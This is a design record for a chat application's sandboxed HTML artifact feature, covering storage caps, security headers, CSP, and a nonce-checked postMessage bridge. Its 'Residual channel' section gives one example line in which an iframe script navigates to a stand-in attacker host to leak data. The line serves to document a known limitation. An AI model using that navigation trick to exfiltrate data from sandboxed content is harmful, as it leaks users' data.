# Sandboxed Interactive Artifacts (`coca.artifact`)

- **Date:** 2026-12-24
- **Status:** Accepted (`v0.13.0` Slice 1)
- **Related:** `AGENTS.md`, `ROADMAP.md`, `server/services/previewPolicy.ts`, `daemon/previewStore.ts`, `src/components/HtmlPreview.tsx`

## Context

Coca already renders ephemeral HTML previews inside `<iframe sandbox="allow-scripts">` with strict `PREVIEW_CSP` (`connect-src 'none'`, `form-action 'none'`, `frame-src 'none'`, `worker-src 'none'`), but `daemon/previewStore.ts` holds previews in RAM for 15 minutes scoped to one `deviceId` with no persistence, no state retention across reloads, and no agent tool to publish or inspect interactive artifacts.

Inspired by Pi Roam's ephemeral team/personal utilities while rejecting self-modifying server code, `coca.artifact` provides **persisted, CSP-locked HTML artifacts** attached to a durable conversation.

## Architecture & Authority Boundaries

1. **Storage (`conversation_artifacts` in `openpi.sqlite`):**
   - Standalone table created by `server/session/artifactMigration.ts` (zero foreign keys or triggers referencing `pi_entries` so fresh-DB startup migrations stay independent of `SqliteStorage.open()`).
   - Canonical HTML bytes live in `conversation_artifacts` (capped at `HTML_PREVIEW_MAX_BYTES` = 2 MiB UTF-8); `artifact_publish` tool results (`output`, `structuredOutput`, `details`) and read tools (`artifact_list`, `artifact_get`) never store or echo HTML bytes (`artifactId`, `title`, `version`, `updatedAt` only). Note that `pi.assistant` entries created by `@earendil-works/pi-durable` inevitably record model-supplied `toolCall.arguments.html`.
   - State JSON (`state_json`) is capped at 64 KiB UTF-8, max nesting depth 16, and rejects `__proto__`, `constructor`, and `prototype` keys anywhere in the tree.
   - Max 32 artifacts per conversation; monotonic `version` incremented on every update.
   - `purgeDeletedDurableConversations()` deletes rows for purged `conversation_id`s inside its cleanup transaction.
2. **First-party durable extension (`coca.artifact`):**
   - Tools: `artifact_publish`, `artifact_list`, `artifact_get`.
   - All tools are `deferred: true` (discovered via `tool_search` when needed) and `callers: ['model']` (never callable directly from QuickJS `codemode` scripts).
3. **HTTP serving (`GET /api/files/artifact/:id`):**
   - Dedicated `daemon/artifactServe.ts` handler (does not overload device-scoped ephemeral `previewStore.ts` RAM slots).
   - Enforces `file-cookie` auth (`checkServerHost` + `hasAllowedFetchSite` + `fileSessions.verify`) **and** verifies the owning conversation is authorized and not deleted in SQLite.
   - Emits `content-security-policy: sandbox allow-scripts; ${PREVIEW_CSP}`, `permissions-policy: ${PREVIEW_PERMISSIONS_POLICY}`, `cross-origin-resource-policy: same-origin`, `x-content-type-options: nosniff`, `referrer-policy: no-referrer`, and `cache-control: private, no-store`.
   - **Residual channel (known browser limitation):** `connect-src 'none'` and `form-action 'none'` block `fetch`/XHR/WebSocket and form submissions, and the sandbox omits `allow-top-navigation` and `allow-popups`, so an artifact cannot navigate the parent or open popups. However, standard HTML/CSP in a plain web page cannot block an iframe script from self-navigating (`location.href = 'https://evil.example/?s=...'`). The UI label therefore reads `Sandboxed · Fetch blocked` rather than claiming all network egress is impossible. Also, `artifact_publish` uses `replay: 'unsafe'` so daemon crash recovery never duplicates artifacts when `artifactId` is omitted.
4. **Hardened opaque-origin `postMessage` state bridge (`src/lib/artifactBridge.ts`):**
   - Because `sandbox="allow-scripts"` omits `allow-same-origin`, every artifact iframe has opaque origin `'null'`.
   - On load/reload, the host generates a random per-mount `nonce` bound to that load cycle, updates `<iframe src>` only after the nonce is minted, flushes any pending debounced state write before reloading, and posts `{ type: 'coca:artifact:init', nonce, state }` strictly once per mount to `iframe.contentWindow`.
   - Every incoming message MUST satisfy `event.source === iframe.contentWindow`, `event.origin === 'null'`, exact `nonce` match, strict Zod schema (`coca:artifact:getState` | `coca:artifact:setState` requiring an explicit `state` key), JSON byte cap (≤ 64 KiB), depth cap (≤ 16), and prototype-key rejection. State persistence is debounced on the host (250ms) and rate-limited server-side (120 writes/min/device in `daemon/rpc/artifactMethods.ts`).
   - Zero RPC, filesystem, shell, network, or navigation access is exposed to artifact scripts.

## Non-Goals

- Multi-user public/unauthenticated artifact sharing (deferred with Scoped Viewer Links).
- Self-modifying daemon plugins or hot-patching server code.
- External CDN scripts/fonts inside artifacts (`connect-src 'none'` stays enforced).
